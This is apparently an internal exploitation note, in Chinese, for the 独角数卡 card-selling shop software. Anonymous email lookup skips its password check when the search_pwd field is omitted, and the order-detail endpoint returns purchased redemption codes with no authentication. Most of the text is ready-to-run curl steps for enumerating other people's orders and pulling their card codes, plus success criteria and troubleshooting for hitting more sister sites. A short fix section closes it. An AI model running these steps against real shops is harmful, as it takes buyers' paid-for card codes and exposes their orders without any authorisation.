# 独角数卡查单链无归属校验（第四例）：任意邮箱枚举 + /detail-order-sn 免鉴权回显兑换凭证

本篇与已有条目（ruiqiuka / oneka / IP 站系列）同一利用点，差异点记录两点：① 又一个 IP 直连姊妹站实例；② 该站「已完成」订单为 demo/种子数据，凭证格式伪造 → 复现取码通道成立但拿不到可兑换真卡，落库时不要写成「拿到真卡」。

## 前置条件
- 无任何账号 / cookie / 登录态，匿名即可
- 目标是原版独角数卡（Laravel + Dcat）：路由 `GET /order-search`、`POST /search-order-by-email`、`GET /detail-order-sn/{sn}`；响应头有 `<name>_session` / `XSRF-TOKEN`
- IP 直连站不要走本地 7891 代理（否则 fake-ip 劫持/超时），用 `curl -ks --max-time 15` 直连

## 复现步骤
1) 取 token + 同源 cookie（token 与 session 绑定，缺 cookie 必 419）
```
curl -ks -c /tmp/c.txt 'https://TARGET/order-search' -o /tmp/p.html
grep -o '_token"[^>]*value="[^"]*"' /tmp/p.html
```
2) 省略 search_pwd 枚举任意邮箱订单（**关键：body 只带 _token + email，绝不带 search_pwd**）
```
curl -ks -b /tmp/c.txt 'https://TARGET/search-order-by-email' \
 --data-urlencode '_token=<TOKEN>' --data-urlencode 'email=test@example.com' | tee /tmp/r.html
# 判据：200，正文含多个 16 位订单号 + 状态（本例 5 单全「已完成」）
# 对照组（证明绕过成立而非邮箱无单）
curl -ks -b /tmp/c.txt 'https://TARGET/search-order-by-email' \
 --data-urlencode '_token=<TOKEN>' --data-urlencode 'email=test@example.com' --data-urlencode 'search_pwd=123456'
# → 200 正文仅「没有」
```
3) 免鉴权直读兑换凭证（不要带任何 cookie/token）
```
curl -ks 'https://TARGET/detail-order-sn/<SN>' -o /tmp/d.html
grep -o 'textarea-kami">[^<]*' /tmp/d.html
# 判据：200，正文含 <textarea class="form-control textarea-kami">****|****</textarea> 且订单状态「已完成」
# 存在性 oracle：GET /detail-order-sn/AAAAAAAAAAAAAAAA → 200 但 3283B 仅「订单不存在」
```
服务端等价逻辑：`if (isset(search_pwd) && search_pwd !== order.search_pwd) return [];` → 不发该字段即整段校验跳过。

## 判据（三条同时成立才算打通取码通道）
- 步骤2 200 且列出他人邮箱订单，带错 pwd 返回「没有」
- 步骤3 对**他人** SN 200 且 `textarea-kami` 明文非空
- 对照不存在的 SN 返回「订单不存在」（长度可区分）
- 最终判定还须做「凭证真伪」一步：凭证能否试兑 / 格式是否合规，见下

## 本例数据面坑（重要，勿误报成功）
- test@example.com 名下 5 单全「已完成」，凭证形如 `82dQre5WTpeXiAGQF|ayFm`（18位|4位），多单凭证重复 → 典型 demo/种子订单
- 判定：取码**通道**已验证可复现；但现网数据面未提供真实买家可兑换卡 → 影响降级，不得写成「拿到真卡 / 资金到账」
- 通用做法：先按品牌官方 CDK 格式反例核验（参考「PocketBase 卡密库全量拖取后的库存真伪判定」条目），格式违官方即判伪造

## 失败常见原因
- POST 419：漏取 /order-search 的 session cookie，或 token 不同源
- 返回「没有」：误带了 search_pwd（哪怕空值也可能被判定），去掉该字段重试
- 无明文：订单为「待支付/已过期」，只有已支付/已完成才渲染交付区
- 直连 IP 站被代理劫持超时：加 `--noproxy '*'` 或去掉 -x
- 卡码看似取到但相同/格式怪：种子订单，按上节判伪

## 修复建议
查单需双要素（订单号 + 邮箱/手机尾号 + 邮件验证码）；search_pwd 缺失必须拒绝而非跳过；detail-order-sn 需会话归属或一次性票据；上架前清理种子订单。
